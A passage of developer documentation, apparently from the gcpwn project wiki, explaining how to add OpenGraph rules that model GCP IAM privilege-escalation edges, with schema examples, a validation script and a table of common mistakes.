"MY_NEW_COMBO_RULE": {
  "requires": [
    { "permissions": ["some.service.create"], "on": "resource-token" }
  ],
  "act_as": { "permissions": ["iam.serviceAccounts.actAs"], "on": "service-account" },
  "edge": "MY_NEW_COMBO_RULE",
  "via": "capability",
  "same_project_sa_required": true,
  "description": "...",
  "example_command": "..."
}
```

The `edge` field should equal the rule name. No `edge_type` field — the terminal edge defaults to the rule name automatically.

### Step 3: For via=resource — add `on` to `requires` group

The `on` field MUST be present. Omitting it silently breaks the hop.

### Step 4: For via=resource with a new resource type — add RunsAs to stage 4

Add a `_add_<resource>_runs_as_edges()` function in `stage_4_resource_expansion.py` that parses the SA email from the row and emits `resource_node → RunsAs → principal_node`. Call it from the section that calls `_add_compute_executes_with_edges` and `_add_cloudrun_runs_as_edges`.

### Step 5: Add permissions to the role map

Every permission must appear in `gcpwn/mappings/og_permission_to_roles_map.json`. If missing, the rule is silently skipped.

```bash
echo "some.service.permission" >> scripts/build_predfined_perm_to_role_input.txt
./scripts/build_predefined_perm_to_roles.sh scripts/build_predfined_perm_to_role_input.txt >> additions.json
# Merge additions.json into og_permission_to_roles_map.json
```

### Step 6: Validate

```bash
modules run process_og_gcpwn_data --expand-inherited --reset --out test_output
# Then:
python3 -c "
import json
with open('test_output/opengraph_test_output.json') as f:
    g = json.load(f)
edges = g.get('graph', {}).get('edges', [])
my_edges = [e for e in edges if e.get('kind') == 'MY_NEW_RULE']
print(f'Found {len(my_edges)} MY_NEW_RULE edges')
for e in my_edges[:5]:
    print(e)
"
```

Check:
- Edge kind appears as the rule name
- Source node is `GCPIamSimpleBinding` (single-perm) or `GCPIamMultiBinding` (combo)
- Target for setIamPolicy is a scope node, not a SA node
- For combo via=capability: intermediate node has kind `GCPIamCapability`
- For combo via=resource: intermediate node is the real resource type

---

## Common Mistakes

| Mistake | Consequence | Fix |
| --- | --- | --- |
| `via=resource` requires group missing `on` field | `hop_selector` is empty; intermediate node resolves to project scope instead of the target resource | Add `"on": "<resource_token>"` to the `requires` group |
| `via=resource` rule for a resource type with no `RunsAs` in stage 4 | Path fires but the terminal edge has no endpoint; the path is orphaned | Add `_add_<resource>_runs_as_edges()` to `stage_4_resource_expansion.py` |
| Adding `edge_type` to a rule | The field does not exist in schema v3 rules; use `edge` for combo hop and leave terminal as default (= rule name) | Remove `edge_type`; set `edge` to the rule name |
| Placing `CAN_READ_SECRET_DATA` in `priv_escalation` | Rule is in `sensitive_resource_access` by design; placing it elsewhere breaks category filtering | Use the correct category key |
| `CAN_MODIFY_PROJECT_IAM` pointing at SA nodes | Wrong targets; the rule means "you can modify who has access to the project", not "you own SAs" | The rule has no `on` field — the binding's own scope (project) is the target |
| `example_command` module name with wrong suffix | `modules run` fails with module-not-found | Verify exact module name in `module_mappings.json` before writing |
| Permission missing from `og_permission_to_roles_map.json` | Rule silently skipped; no edges emitted | Run the mapping build script and merge output (see Adding a New Rule step 5) |

---

*For the full node/edge type table see [OpenGraph - Node/Edge Tables](OpenGraph-Node-Edge-Tables). For verbose rule form and scope tokens see [OpenGraph - Add Your Own Content](OpenGraph-Add-Your-Own-Content). For flags and usage see [OpenGraph Overview and Usage](OpenGraph-Overview-and-Usage).*
